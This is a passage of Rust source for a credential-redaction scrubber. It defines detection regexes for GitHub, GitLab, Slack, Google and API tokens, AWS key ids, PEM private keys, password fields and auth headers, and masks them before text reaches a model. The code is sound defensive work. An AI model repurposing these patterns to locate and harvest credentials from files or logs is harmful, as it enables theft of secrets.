            j += 1;
        }
        let group = &spans[i..j];
        let label = group
            .iter()
            .find(|s| s.known && s.range == (start..end))
            .or_else(|| group.iter().find(|s| !s.known))
            .unwrap_or(&group[0])
            .label
            .as_str();
        out.push_str(&text[cursor..start]);
        let at = out.len();
        out.push_str("[REDACTED:");
        out.push_str(label);
        out.push(']');
        map.push((at..out.len(), start..end));
        cursor = end;
        i = j;
    }
    out.push_str(&text[cursor..]);
    (out, map)
}

/// Replace well-known credential shapes (GitHub/GitLab/Slack/API tokens, AWS key ids, auth
/// headers, private keys, URL userinfo, JWTs) with `[REDACTED:<shape>]`.
#[must_use]
pub fn pattern_scrub(text: &str) -> String {
    let mut spans = pattern_spans(text);
    spans.extend(hidden_split_spans(text, |_| Vec::new()));
    replace_spans(text, spans)
}

/// chela#404: one credential shape of the model-path subset. This table is the single source
/// for the matcher, the literal pre-filter and the cut-tail guard, so a label cannot be in
/// the subset without a needle. `strict` shapes also refuse a `-` or `.` before the opener
/// (`--sk-foo`, a CSS class). The display engine ([`PATTERNS`]) is a separate, wider list and
/// is unchanged.
struct Shape {
    label: &'static str,
    openers: &'static [&'static str],
    /// Regex for what follows the opener.
    body: &'static str,
    strict: bool,
}

const SHAPES: [Shape; 6] = [
    Shape {
        label: "github-token",
        openers: &["ghp_", "gho_", "ghu_", "ghs_", "ghr_", "github_pat_"],
        body: r"[A-Za-z0-9_]{20,}",
        strict: false,
    },
    Shape {
        label: "gitlab-token",
        openers: &["glpat-", "glptt-", "gldt-", "glrt-"],
        body: r"[A-Za-z0-9_\-]{20,}",
        strict: false,
    },
    Shape {
        label: "api-key",
        openers: &["sk-"],
        body: r"[A-Za-z0-9_\-]{20,}",
        strict: true,
    },
    Shape {
        label: "slack-token",
        openers: &[
            "xoxa-", "xoxb-", "xoxc-", "xoxd-", "xoxe-", "xoxo-", "xoxp-", "xoxr-", "xoxs-",
            "xapp-",
        ],
        body: r"[A-Za-z0-9\-]{10,}",
        strict: false,
    },
    Shape {
        label: "aws-key-id",
        openers: &["AKIA", "ASIA"],
        // A 17th upper-case/digit means a longer word, not a key id (dropped below).
        body: r"[A-Z0-9]{16}[A-Z0-9]?",
        strict: false,
    },
    // chela#541: a Google API key.
    Shape {
        label: "google-api-key",
        openers: &["AIza"],
        body: r"[0-9A-Za-z_\-]{35,}",
        strict: false,
    },
];

/// The subset labels: every [`SHAPES`] label plus the PEM `private-key`.
#[cfg(test)]
fn credential_labels() -> Vec<&'static str> {
    let mut v: Vec<&'static str> = SHAPES.iter().map(|s| s.label).collect();
    v.push("private-key");
    v
}

/// A complete ANSI escape: CSI (`\x1b[K`, `\x1b[2K`, `\x1b[?25l`, SGR), OSC (hyperlinks, titles)
/// or a charset designation.
const ESC: &str = r"\x1b(?:\[[0-?]*[ -/]*[@-~]|\][^\x07\x1b]*(?:\x07|\x1b\\)|[()][0-9A-Za-z])";

/// What may stand before an opener: the text start, a non-word character, a JSON-escaped
/// `\n` `\r` `\t` or `\uXXXX` (as text), a URL `%XX` escape or a complete ANSI escape. A strict
/// shape also refuses `-` and `.`.
fn shape_regexes() -> &'static [Regex] {
    static COMPILED: OnceLock<Vec<Regex>> = OnceLock::new();
    COMPILED.get_or_init(|| {
        SHAPES
            .iter()
            .map(|sh| {
                let before = if sh.strict {
                    r"[^A-Za-z0-9_.\-]"
                } else {
                    r"[^A-Za-z0-9_]"
                };
                let openers: Vec<String> = sh.openers.iter().map(|o| regex::escape(o)).collect();
                Regex::new(&format!(
                    r"(?:^|{before}|\\[nrt]|\\u[0-9a-fA-F]{{4}}|%[0-9a-fA-F]{{2}}|{ESC})(?P<t>(?:{}){})",
                    openers.join("|"),
                    sh.body
                ))
                .expect("credential shape compiles")
            })
            .collect()
    })
}

fn pem_regexes() -> &'static (Regex, Regex) {
    static COMPILED: OnceLock<(Regex, Regex)> = OnceLock::new();
    COMPILED.get_or_init(|| {
        (
            Regex::new(r"(?i)-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----").expect("pem head"),
            Regex::new(r"(?i)-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----").expect("pem end"),
        )
    })
}

/// Label of a block that ran to the end of the text with no END marker: the marker says so,
/// so the model knows the rest of the output was withheld, not absent.
const PEM_NOTE_LABEL: &str = "private-key \u{2014} no END marker; rest of output withheld";

/// The whole marker for [`PEM_NOTE_LABEL`]. A segmented reader (the monitor) cannot know at
/// a header's segment whether its END arrives later, so it writes the plain
/// `[REDACTED:private-key]` there and appends this when the stream ends still inside the block.
pub const PEM_NO_END_MARKER: &str =
    "[REDACTED:private-key \u{2014} no END marker; rest of output withheld]";

/// What a PEM scan leaves open at the end of the text.
#[derive(Clone, Copy, Default, PartialEq, Eq, Debug)]
pub enum PemCarry {
    /// Nothing is open.
    #[default]
    Clear,
    /// An open block has no END yet: everything is withheld until one.
    Inside,
}

/// PEM spans. EVERY header is an OPEN BLOCK, whatever follows it on its line (`$` from
/// `cat -A`, an ANSI reset, a comment, a timestamp, a fence, a closing quote) and whatever
/// precedes it (indent, log prefix, `> `, YAML, an opening quote): it masks through the
/// matching END, or to the end of the text, where the marker says the rest was withheld. A
/// source file or doc that only mentions the header literal loses the rest of its text, with
/// a visible note (chela#440: the inline-literal precision was removed, fail-closed).
/// This is the single authority for the one-shot scrub and the monitor's per-line carry, so
/// the two agree. `note` writes the no-END label when a block runs to the end of `text`.
fn pem_spans(text: &str, note: bool, out: &mut Vec<Span>) -> PemCarry {
    let (head, tail) = pem_regexes();
    let (mut at, mut state) = (0, PemCarry::Clear);
    while let Some(m) = head.find_at(text, at) {
        let (block_end, open) = block_end(text, m.end(), tail);
        state = if open {
            PemCarry::Inside
        } else {
            PemCarry::Clear
        };
        out.push(Span {
            range: m.start()..block_end,
            label: if open && note {
                PEM_NOTE_LABEL
            } else {
                "private-key"
            }
            .to_string(),
            known: false,
        });
        at = block_end;
    }
    state
}

/// Where an open block starting at `from` ends: after the END marker, or the end of the text
/// (`true`: no END, the block stays open).
fn block_end(text: &str, from: usize, tail: &Regex) -> (usize, bool) {
    tail.find(&text[from..])
        .map_or((text.len(), true), |t| (from + t.end(), false))
}

/// A body of only `x` / `X` (`ghp_xxxx…`) or the AWS documentation key is a placeholder,
/// not a credential.
fn is_placeholder(token: &str, opener_len: usize) -> bool {
    let body = &token.as_bytes()[opener_len..];
    token == "AKIAIOSFODNN7EXAMPLE" || body.iter().all(|&c| matches!(c, b'x' | b'X'))
}

/// Every [`SHAPES`] / PEM span in `text`, on the original bytes.
#[must_use]
pub fn credential_spans(text: &str) -> Vec<Span> {
    credential_spans_open(text, true).0
}

/// [`credential_spans`] and whether the text ends inside a standalone PEM block.
fn credential_spans_open(text: &str, note: bool) -> (Vec<Span>, PemCarry) {
    let literal = SHAPES
        .iter()
        .flat_map(|s| s.openers.iter())
        .any(|o| text.contains(o));
    if !literal && !text.contains("-----") {
        return (Vec::new(), PemCarry::Clear);
    }
    let mut spans = Vec::new();
    if literal {
        for (shape, re) in SHAPES.iter().zip(shape_regexes()) {
            for caps in re.captures_iter(text) {
                let t = caps.name("t").expect("token group");
                let token = t.as_str();
                let opener = shape
                    .openers
                    .iter()
                    .find(|o| token.starts_with(**o))
                    .map_or(0, |o| o.len());
                if shape.label == "aws-key-id" && token.len() == opener + 17 {
                    continue;
                }
                if is_placeholder(token, opener) {
                    continue;
                }
                spans.push(Span {
                    range: t.range(),
                    label: shape.label.to_string(),
                    known: false,
                });
            }
        }
    }
    let state = if text.contains("-----") {
        pem_spans(text, note, &mut spans)
    } else {
        PemCarry::Clear
    };
    (spans, state)
}

/// [`credential_scrub`] for a text that arrives in segments (monitor lines). `state` carries
/// the PEM block across calls: while [`PemCarry::Inside`], everything up to the END marker is
/// dropped (the marker for the block was already written with its header), so a header masked
/// in one segment cannot leave its body to the next.
#[must_use]
pub fn credential_scrub_carry(text: &str, state: &mut PemCarry) -> String {
    let mut text = text;
    if *state == PemCarry::Inside {
        match pem_regexes().1.find(text) {
            None => return String::new(),
            Some(m) => text = &text[m.end()..],
        }
    }
    let (mut spans, next) = credential_spans_open(text, false);
    *state = next;
    spans.extend(hidden_split_spans(text, |_| Vec::new()));
    if spans.is_empty() {
        text.to_string()
    } else {
        replace_spans(text, spans)
    }
}

/// Replace every credential-shaped span in `text` with `[REDACTED:<label>]`; every other
/// byte is unchanged. A pure function of `text`: no config, env or file read. The model path
/// is lossy by design: a credential-shaped literal in a file the model reads shows as a
/// marker, so an Edit `old_string` taken from that view will not match the file.
#[must_use]
pub fn credential_scrub(text: &str) -> String {
    let spans = credential_spans(text);
    if spans.is_empty() {
        return text.to_string();
    }
    replace_spans(text, spans)
}

/// Longest trailing run [`credential_prefix_tail`] looks at.
const TAIL_SCAN_MAX: usize = 256;

/// chela#404: byte index where a trailing credential opener that does not match yet starts
/// in `text`, or `None`. For a capture cut short (timeout, size cap): `ghp_abc` at the cut
/// matches nothing, but the rest of the token was lost, not absent. Reads at most the last
/// [`TAIL_SCAN_MAX`] bytes; a tail the scrub already masks is not reported.
#[must_use]
pub fn credential_prefix_tail(text: &str) -> Option<usize> {
    let bytes = text.as_bytes();
    let floor = bytes.len().saturating_sub(TAIL_SCAN_MAX);
    let mut start = bytes.len();
    while start > floor {
        let b = bytes[start - 1];
        if b.is_ascii_alphanumeric() || b == b'_' || b == b'-' {
            start -= 1;
        } else {
            break;
        }
    }
    let mut cut = None;
    // A run that hit the scan floor is longer than any unmatched opener.
    if start > floor || floor == 0 {
        let run = &text[start..];
        let is_opener_front = run.len() >= 2
            && SHAPES
                .iter()
                .flat_map(|s| s.openers.iter())
                .any(|o| o.starts_with(run) || run.starts_with(o))
            && credential_scrub(run) == run;
        if is_opener_front {
            cut = Some(start);
        }
    }
    // `-----BEGIN` cut mid-opener (the whole-key rule masks it once complete).
    let pem = "-----BEGIN";
    for len in (5..=pem.len().min(bytes.len())).rev() {
        if text.is_char_boundary(bytes.len() - len) && pem.starts_with(&text[bytes.len() - len..]) {
            let at = bytes.len() - len;
            cut = Some(cut.map_or(at, |c: usize| c.min(at)));
            break;
        }
    }
    cut
}

/// W3-B (chela#1376): a password-type key (as [`is_password_type_key`]) with a `:`
/// separator: JSON `"password": "v"`, YAML `password: v`. Blanks may surround the `:`, an
/// optional (escaped) quote closes the key (`cq`), and the separator itself ends the key
/// (`passwords:`, `password_hint:` do not match). `=` stays with main's auth-param shape
/// (a spaced `password = 'x'` is code).
const PASSWORD_FIELD: &str = r#"(?i)(?:^|[^A-Za-z0-9+]|\\[nrt])(?P<k>(?:[A-Za-z0-9]*[_.\-]+)?(?:password|passwd))(?P<cq>\\?["'])?[ \t]*:[ \t]*(?P<s>)"#;

/// W3-B (chela#1377): the auth-header pattern anchored at a keyword, its value capture cut
/// to the first character (the value is read from the full text).
fn header_head() -> &'static Regex {
    static HEAD: OnceLock<Regex> = OnceLock::new();
    HEAD.get_or_init(|| Regex::new(concat!("^(?:", auth_header_head!(), "))")).expect("compiles"))
}

fn password_field() -> &'static Regex {
    static FIELD: OnceLock<Regex> = OnceLock::new();
    FIELD.get_or_init(|| Regex::new(PASSWORD_FIELD).expect("password field compiles"))
}

/// W3-B (chela#1387): the length of the token68 run at the start of `b`.
fn token_run(b: &[u8], rules: Rules) -> usize {
    if rules == Rules::Main {
        return b
            .iter()
            .take_while(|c| c.is_ascii_alphanumeric() || b"-._~+/".contains(c))
            .count();
    }
    // chela#67: RFC 7235 token68 (`=` padding included) plus `,` and `:`, which credentials
    // after an unknown scheme carry (`a,b:c`). A `name=value` item stops at its `=`, so it
    // is not this run.
    let n = b
        .iter()
        .take_while(|c| c.is_ascii_alphanumeric() || b"-._~+/,:".contains(c))
        .count();
    n + b[n..].iter().take_while(|c| **c == b'=').count()
}

/// W3-B (chela#1387): an RFC 7235 auth-scheme: a non-empty run of token characters.
fn is_scheme_word(w: &str) -> bool {
    !w.is_empty()
        && w.bytes()
            .all(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&c))
}

/// W3-B (chela#1387): for a header value `s` whose mask `len` is its first word alone (an
/// unknown one-word scheme, as main masks it), the bare credential token after it: its
/// start and its mask end. The token is a token68 with no `=` (a `name=` item is main's
/// list) and neither word is a status word. Over the cap it masks with the known-scheme
/// rule ([`capped_end`]), which a closing quote ends.
fn unknown_scheme_token(s: &str, len: usize, rules: Rules) -> Option<(usize, usize)> {
    let end = |s: &str| {
        s.find(|c| is_token_end(c) || "\"'\\".contains(c))
            .unwrap_or(s.len())
    };
    let first = end(s);
    let skipped = gap(&s.as_bytes()[first..]);
    let token = &s[first + skipped..];
    let tok = end(token);
    let (word, t) = (&s[..first], &token[..tok]);
    let closed = token
        .as_bytes()
        .get(tok)
        .is_some_and(|c| b"\"'\\".contains(c));
    if len != first
        || skipped == 0
        || !is_scheme_word(word)
        || tok == 0
        || token_run(t.as_bytes(), rules) != tok
        // A URL is command text, not a credential (`Authorization:x https://h.invalid`); a
        // trailing `:` is a mapping key (`authorization:`), and `name=` before a quote opens
        // a quoted value (`status="x"`).
        || rules == Rules::New && t.contains("://")
        || rules == Rules::New && t.ends_with(':')
        // The next header's own name (`Authorization:Foo`) is not this one's token.
        || rules == Rules::New
            && t.find([':', '=', ',']).is_some_and(|i| is_auth_keyword(&t[..i]))
        || rules == Rules::New && t.ends_with('=') && closed
        || [word, t].into_iter().any(is_benign_header_value)
    {
        return None;
    }
    let tail = if !closed && reached_cap(token, cap_len(token), None) {
        capped_end(token)
    } else {
        tok
    };
    Some((first + skipped, first + skipped + tail))
}

/// W3-B (chela#1376): the end of a bare YAML `password:` value at `i`, and the bytes read.
/// A plain scalar runs to its line end (a real or JSON-escaped break), a ` #` comment, or a
/// blank before a later `name:` key whose `:` a blank or the line end follows (YAML's
/// separator; `=` and `a:b` stay in the value). A quote inside it does not end it. Trailing
/// blanks are excluded. Each blank run is read once, so the work is linear.
fn yaml_value_scan(b: &[u8], i: usize) -> (usize, usize) {
    let (mut j, mut end, mut work) = (i, i, 0);
    if b.get(i) == Some(&b'#') && i > 0 && matches!(b[i - 1], b' ' | b'\t') {
        return (i, 0);
    }
    while let Some(&c) = b.get(j) {
        work += 1;
        match c {
            b'\\' => match escape_run(b, j) {
                Some(n) => (j, end) = (j + n, j + n),
                None => break,
            },
            b'\r' | b'\n' => break,
            b' ' | b'\t' => {
                let run = b[j..]
                    .iter()
                    .take_while(|c| matches!(c, b' ' | b'\t'))
                    .count();
                j += run;
                let name = b[j..]
                    .iter()
                    .take_while(|c| c.is_ascii_alphanumeric() || b"_.-".contains(c))
                    .count();
                let blanks = b[j + name..]
                    .iter()
                    .take_while(|c| matches!(c, b' ' | b'\t'))
                    .count();
                work += run + name + blanks;
                let colon = j + name + blanks;
                let key = name > 0
                    && b.get(colon) == Some(&b':')
                    && matches!(b.get(colon + 1), None | Some(b' ' | b'\t' | b'\r' | b'\n'));
                if b.get(j) == Some(&b'#') || key {
                    break;
                }
            }
            _ => (j, end) = (j + 1, j + 1),
        }
    }
    (end, work)
}

/// W3-B: the markers a scrub emitted (`markers`, sorted ranges of the text before `map`'s
/// replacement), carried through it: a marker a new span overlaps is absorbed into that
/// span's marker, the others shift, and the new markers join. Only emitted markers are
/// opaque to the W3-B rules; a `[REDACTED:` the input already held is plain text.
fn carry_markers(markers: &[Range<usize>], map: &MarkerMap) -> Vec<Range<usize>> {
    let mut out: Vec<Range<usize>> = map.iter().map(|(o, _)| o.clone()).collect();
    for m in markers {
        let i = map.partition_point(|(_, s)| s.end <= m.start);
        if map.get(i).is_some_and(|(_, s)| s.start < m.end) {
            continue;
        }
        let shift = |p: usize| {
            i.checked_sub(1)
                .map_or(p, |i| p + map[i].0.end - map[i].1.end)
        };
        out.push(shift(m.start)..shift(m.end));
    }
    out.sort_by_key(|r| r.start);
    out
}

/// W3-B: [`crate::text::sanitize_one_line`] with the emitted `markers` carried through it.
/// Markers are printable ASCII, which it keeps, so it runs on the text between them; if that
/// ever differs from one call on the whole text, the whole-text result is used and no
/// marker is carried (none is then opaque, which only masks more).
fn sanitize_markers(
    text: &str,
    markers: &[Range<usize>],
    org: Option<&mut Org>,
) -> (String, Vec<Range<usize>>) {
    let whole = crate::text::sanitize_one_line(text);
    let (mut out, mut kept, mut at) = (String::with_capacity(text.len()), Vec::new(), 0);
    let mut moved = Org::new();
    let from = org.as_deref();
    for m in markers {
        let run = crate::text::sanitize_one_line(&text[at..m.start]);
        if let Some(o) = from {
            moved.extend(align_sanitized(&text[at..m.start], &o[at..m.start], &run));
            moved.extend_from_slice(&o[m.clone()]);
        }
        out.push_str(&run);
        kept.push(out.len()..out.len() + m.len());
        out.push_str(&text[m.clone()]);
        at = m.end;
    }
    let run = crate::text::sanitize_one_line(&text[at..]);
    if let Some(o) = from {
        moved.extend(align_sanitized(&text[at..], &o[at..], &run));
    }
    out.push_str(&run);
    if out == whole {
        if let Some(o) = org {
            *o = moved;
        }
        (out, kept)
    } else {
        if let Some(o) = org {
            *o = align_sanitized(text, o, &whole);
        }
        (whole, Vec::new())
    }
}

/// Where each byte of a text came from in the original input: the byte's range there (a
/// marker's, the whole range it replaced). Only the main pass of [`scrub_one_line`] keeps it,
/// so the new masks, found on the original, can be mapped onto main's output.
type Org = Vec<(u32, u32)>;

/// The origin of each byte of `out`, [`crate::text::sanitize_one_line`] of `run`, whose bytes
/// have origins `o`: a kept char keeps its origin, a dropped one has none. An origin that
/// cannot be told reads as the whole input (the caller then masks more, never less).
fn align_sanitized(run: &str, o: &[(u32, u32)], out: &str) -> Org {
    let mut res = Org::with_capacity(out.len());
    let mut chars = out.chars().peekable();
    for (p, c) in run.char_indices() {
        let Some(&n) = chars.peek() else { break };
        let expect = if matches!(c, '\n' | '\t' | '\r' | '\u{2028}' | '\u{2029}') {
            ' '
        } else {
            c
        };
        if n == expect {
            chars.next();
            let r = o[p..p + c.len_utf8()]
                .iter()
                .fold((u32::MAX, 0), |a, x| (a.0.min(x.0), a.1.max(x.1)));
            res.extend(std::iter::repeat_n(r, n.len_utf8()));
        }
    }
    if res.len() == out.len() {
        res
    } else {
        vec![(0, u32::MAX); out.len()]
    }
}

/// [`replace_mapped`], with `org` (the origins of `text`'s bytes) carried to the result.
fn replace_org(text: &str, spans: Vec<Span>, org: Option<&mut Org>) -> (String, MarkerMap) {
    let (out, map) = replace_mapped(text, spans);
    if let Some(o) = org {
        let mut moved = Org::with_capacity(out.len());
        let mut cur = 0;
        for (out_r, src) in &map {
            moved.extend_from_slice(&o[cur..src.start]);
            let r = o[src.clone()]
                .iter()
                .fold((u32::MAX, 0), |a, x| (a.0.min(x.0), a.1.max(x.1)));
            moved.extend(std::iter::repeat_n(r, out_r.len()));
            cur = src.end;
        }
        moved.extend_from_slice(&o[cur..]);
        *o = moved;
    }
    (out, map)
}

/// A char as the sink stages read it: dropped (`None`: a control, bidi or invisible char) or
/// folded (any whitespace is one blank).
fn canon(c: char) -> Option<char> {
    if c.is_whitespace() {
        Some(' ')
    } else if c.is_control() || crate::text::is_bidi_or_invisible(c) {
        None
    } else {
        Some(c)
    }
}

/// [`canon`] of each char of `text`; a blank after a blank is dropped, so a CR LF pair (one
/// break or two blanks, as the sink wrote it) reads the same both ways.
fn canon_run(text: &str) -> Vec<Option<char>> {
    let mut out: Vec<Option<char>> = Vec::new();
    let mut blank = false;
    for c in text.chars() {
        let k = canon(c);
        out.push(if k == Some(' ') && blank { None } else { k });
        match k {
            Some(' ') => blank = true,
            Some(_) => blank = false,
            None => {}
        }
    }
    out
}

/// Marker-shaped brackets in byte order, without pairing a forged opener with a later one.
fn marker_ranges(out: &str) -> impl Iterator<Item = Range<usize>> + '_ {
    const MARK: &str = "[REDACTED:";
    let mut openers = out.match_indices(MARK).map(|(i, _)| i).peekable();
    let mut closes = out.match_indices(']').map(|(i, _)| i).peekable();
    std::iter::from_fn(move || {
        while let Some(start) = openers.next() {
            let body = start + MARK.len();
            while closes.next_if(|&end| end < body).is_some() {}
            let &end = closes.peek()?;
            if end > body && !openers.peek().is_some_and(|&next| next < end) {
                return Some(start..end + 1);
            }
        }
        None
    })
}

/// chela#66 round 2: the origin of each byte of `out`, a multi-stage sink's output for
/// `original`, found by alignment: the text between markers is main's text read in order
/// (dropped and folded chars aside), and a marker covers what lies between two of those
/// runs. Returns the origins and the marker ranges of `out`. Alignment only places the new
/// masks; `out` itself is main's, so a wrong guess can never show a byte main hides. Where it
/// cannot place a byte its origin reads as the whole input (more masking, never less).
fn align_origin(
    original: &str,
    out: &str,
    ends_at: impl Fn(u32) -> bool,
) -> (Org, Vec<Range<usize>>) {
    let src: Vec<(char, u32, u32)> = original
        .char_indices()
        .zip(canon_run(original))
        .map(|((i, c), k)| (k, i as u32, (i + c.len_utf8()) as u32))
        .fold(Vec::<(char, u32, u32)>::new(), |mut v, (k, a, b)| {
            match (k, v.last_mut()) {
                (Some(' '), Some(l)) if l.0 == ' ' && l.2 >= a => l.2 = b,
                (Some(k), _) => v.push((k, a, b)),
                (None, Some(l)) if l.0 == ' ' && l.2 == a => l.2 = b,
                _ => {}
            }
            v
        });
    let unknown = (0, u32::MAX);
    let mut org: Org = Vec::with_capacity(out.len());
    let markers: Vec<_> = marker_ranges(out).collect();
    let (mut cursor, mut work, budget) = (0usize, 0usize, 64 * (out.len() + src.len() + 1));
    let mut pos = 0;
    let mut failed = false;
    let mut prior = 0..0;
    for m in markers.iter().map(|m| Some(m.clone())).chain([None]) {
        let lit_end = m.as_ref().map_or(out.len(), |m| m.start);
        let lit = &out[pos..lit_end];
        let kinds = canon_run(lit);
        let want: Vec<char> = kinds.iter().flatten().copied().collect();
        // Where the literal starts in `src`: right at the cursor when no marker precedes it,
        // flush with the end when none follows it, else the first place it is found after the
        // cursor (what lies between is what the marker before hid).
        let hit_n = |p: usize, n: usize| {
            p + n <= src.len() && want[..n].iter().zip(&src[p..]).all(|(a, b)| *a == b.0)
        };
        let hit = |p: usize| hit_n(p, want.len());
        let probe = |p: usize| hit_n(p, want.len().min(64));
        let mut start = cursor;
        if m.is_none() && !want.is_empty() && src.len() >= want.len() + cursor {
            // Flush with the end, but for the blanks the sink trimmed off it.
            let slack = src
                .iter()
                .rev()
                .take_while(|c| c.0 == ' ')
                .count()
                .min(src.len() - want.len() - cursor);
            let end = (0..=slack).find(|k| hit(src.len() - want.len() - k));
            start = src.len() - want.len() - end.unwrap_or(0);
            failed |= end.is_none();
        } else if !want.is_empty() && !failed {
            let first_marker = pos == 0;
            // The first place it is found, unless a place within the next few thousand chars
            // starts where a new span ends: a marker main wrote ends where its span does, and
            // a repeated char inside the hidden text (`-` in `secret-val-9-`) must not pass for
            // the literal after it.
            let mut best = None;
            let mut seen = 0;
            while start < src.len() && !first_marker {
                if probe(start) {
                    best.get_or_insert(start);
                    if ends_at(src[start].1) {
                        best = Some(start);
                        break;
                    }
                }
                start += 1;
                seen += 1;
                work += want.len().min(8);
                if work > budget {
                    failed = true;
                    break;
                }
                if best.is_some() && seen > 4096 {
                    break;
                }
            }
            if let Some(b) = best {
                start = b;
            }
            failed |= !hit(start);
        } else if !want.is_empty() {
            failed = true;
        }
        // The marker before this literal covers `src[cursor..start]`.
        let cover = if failed {
            unknown
        } else {
            let a = src.get(cursor).map_or(original.len() as u32, |x| x.1);
            let b = src.get(start).map_or(original.len() as u32, |x| x.1);
            (a, b.max(a))
        };
        org[prior.clone()].fill(cover);
        // The literal's bytes.
        let mut idx = start;
        for (c, k) in lit.chars().zip(kinds) {
            let o = match k {
                Some(k) if !failed && idx < src.len() && src[idx].0 == k => {
                    let r = (src[idx].1, src[idx].2);
                    idx += 1;
                    r
                }
                Some(_) => unknown,
                None => idx
                    .checked_sub(1)
                    .and_then(|i| src.get(i))
                    .map_or(unknown, |x| (x.1, x.2)),
            };
            org.extend(std::iter::repeat_n(o, c.len_utf8()));
        }
        cursor = idx;
        // The marker after it: its bytes are filled when the next literal is placed.
        if let Some(m) = m {
            org.extend(std::iter::repeat_n(unknown, m.len()));
            pos = m.end;
            prior = m;
        }
    }
    // The last marker (if the text ends in one) covers the rest of `src`.
    if let Some(last) = markers.last() {
        if last.end == out.len() {
            let a = src.get(cursor).map_or(original.len() as u32, |x| x.1);
            let rest = if failed {
                unknown
            } else {
                (a, original.len() as u32)
            };
            for o in &mut org[last.clone()] {
                *o = rest;
            }
        }
    }
    (org, markers)
}

/// The new rules' spans (`extra`, ranges of `original`) as ranges of `out`, a multi-stage
/// sink's output for it: plain text only, never a marker. See [`align_origin`]. Two sets:
/// the spans as the code before PR 567 placed them, and that same pass with the PR 567
/// producers, placed on its own (empty under [`without_extras`]); the caller makes every
/// decision on the first and only adds the second (chela#485 class B).
#[must_use]
pub fn spans_by_alignment(original: &str, out: &str, extra: Vec<Span>) -> (Vec<Span>, Vec<Span>) {
    // chela#44 round 3c: the same New pass under main's rule set ([`only_rules`]) is placed
    // as main placed it and joins, so the result masks every byte main's masks.
    let with = EXTRA_PASS.with(|c| {
        let mut c = c.borrow_mut();
        let i = c.iter().rposition(|(key, _)| same_spans(key, &extra))?;
        Some(c.remove(i).1)
    });
    let mut spans = place_by_alignment(original, out, extra);
    if let Some((on_original, on_out)) = MAIN_FLOOR.with(std::cell::RefCell::take) {
        spans.extend(place_by_alignment(original, out, on_original));
        spans.extend(on_out);
    }
    // PR 567: the same pass with the new producers, placed on its own: alignment reads the
    // ends of the spans it places, so the new spans never move where it puts main's.
    let mut added = Vec::new();
    if let Some((on_original, on_out)) = with {
        added.extend(place_by_alignment(original, out, on_original));
        added.extend(on_out);
    }
    spans.retain(|s| s.range.end <= out.len());
    added.retain(|s| s.range.end <= out.len());
    (spans, added)
}

/// chela#541: [`scrub_one_line`] of `text`, also masking `spans` (ranges of `text`) placed on
/// the line by origin: the union of both views. A span that cannot be placed masks the line.
#[must_use]
pub fn scrub_one_line_union(text: &str, spans: Vec<Span>) -> String {
    let line = scrub_line(text);
    replace_spans(&line, spans_by_alignment(text, &line, spans).0)
}

/// chela#601: `text` with each `(value, label)` masked where it shows verbatim, longest first;
/// `None` (fail closed) past 64 values or when an 8-byte piece of one still shows after.
#[must_use]
pub fn mask_verbatim(text: &str, mut values: Vec<(&str, &str)>) -> Option<String> {
    values.retain(|(v, _)| !v.is_empty());
    values.sort_unstable();
    values.dedup_by_key(|(v, _)| *v);
    values.sort_by_key(|(v, _)| std::cmp::Reverse(v.len()));
    let mut out = text.to_string();
    for (v, label) in values.iter().take(64) {
        out = out.replace(v, &format!("[REDACTED:{label}]"));
    }
    let shown: std::collections::HashSet<&[u8]> = out.as_bytes().windows(8).collect();
    let piece = |(v, _): &(&str, &str)| v.as_bytes().windows(8).any(|w| shown.contains(w));
    (values.len() <= 64 && !values.iter().any(piece)).then_some(out)
}

/// [`spans_by_alignment`] of one span set.
pub fn place_by_alignment(original: &str, out: &str, extra: Vec<Span>) -> Vec<Span> {
    if extra.iter().any(|s| s.range.end > original.len()) {
        return vec![Span {
            range: 0..out.len(),
            label: "unaligned".to_string(),
            known: false,
        }];
    }
    if extra.is_empty() {
        return Vec::new();
    }
    let mut ends: Vec<u32> = extra.iter().map(|s| s.range.end as u32).collect();
    ends.sort_unstable();
    let (org, markers) = align_origin(original, out, |end| ends.binary_search(&end).is_ok());
    spans_from_origin(out, &org, &markers, extra, true)
}

/// The spans over `main` (main's output, `markers` its emitted markers, `org` its origins)
/// that cover bytes of the original input in `extra`: only plain text, never a marker. With
/// `join` (only on a finished output, never on text a rule reads next), a marker that touches
/// such a span joins it.
fn spans_from_origin(
    main: &str,
    org: &Org,
    markers: &[Range<usize>],
    mut extra: Vec<Span>,
    join: bool,
) -> Vec<Span> {
    if extra.is_empty() {
        return Vec::new();
    }
    extra.sort_by_key(|s| s.range.start);
    // Merged source ranges, each with the label of its first span (`auth-param` for the block
    // rule, the shape's own for [`new_shape_spans`]).
    let mut merged: Vec<(Range<u32>, &str)> = Vec::new();
    for s in &extra {
        let (a, b) = (s.range.start as u32, s.range.end as u32);
        match merged.last_mut() {
            Some((l, _)) if a <= l.end => l.end = l.end.max(b),
            _ => merged.push((a..b, &s.label)),
        }
    }
    let hit = |&(s, e): &(u32, u32)| {
        let i = merged.partition_point(|(r, _)| r.end <= s);
        merged.get(i).filter(|(r, _)| r.start < e).map(|(_, l)| *l)
    };
    let (mut spans, mut run, mut m) = (Vec::new(), None::<(usize, &str)>, 0);
    for i in 0..=main.len() {
        while m < markers.len() && markers[m].end <= i {
            m += 1;
        }
        let plain = i < main.len() && !markers.get(m).is_some_and(|r| r.start <= i);
        match org.get(i).and_then(hit).filter(|_| plain) {
            Some(label) => {
                run.get_or_insert((i, label));
            }
            None => {
                if let Some((start, label)) = run.take() {
                    spans.push(Span {
                        range: start..i,
                        label: label.to_string(),
                        known: false,
                    });
                }
            }
        }
    }
    // chela#440 (#377): a marker that touches a run and stands for bytes of the same source
    // range joins it, so one source value gives one marker, not two side by side
    // (`password: |` block: main's marker for `|`, then the block's). A merge over the union
    // of the two, which masks nothing more and nothing less.
    let joins = |r: &Range<usize>| join && extras() && org.get(r.start).and_then(hit).is_some();
    for s in &mut spans {
        let i = markers.partition_point(|r| r.end < s.range.start);
        if let Some(r) = markers
            .get(i)
            .filter(|r| r.end == s.range.start && joins(r))
        {
            s.range.start = r.start;
        }
        let i = markers.partition_point(|r| r.start < s.range.end);
        if let Some(r) = markers
            .get(i)
            .filter(|r| r.start == s.range.end && joins(r))
        {
            s.range.end = r.end;
        }
    }
    spans
}

/// W3-B (chela#1377): the next supported header name at or after `from`: its start and
/// length. It starts on a header-name boundary (not after an ASCII letter or digit, `-` or
/// `_`), in the original text, and the whole name is taken (`proxy-authorization`, never its
/// `authorization` suffix).
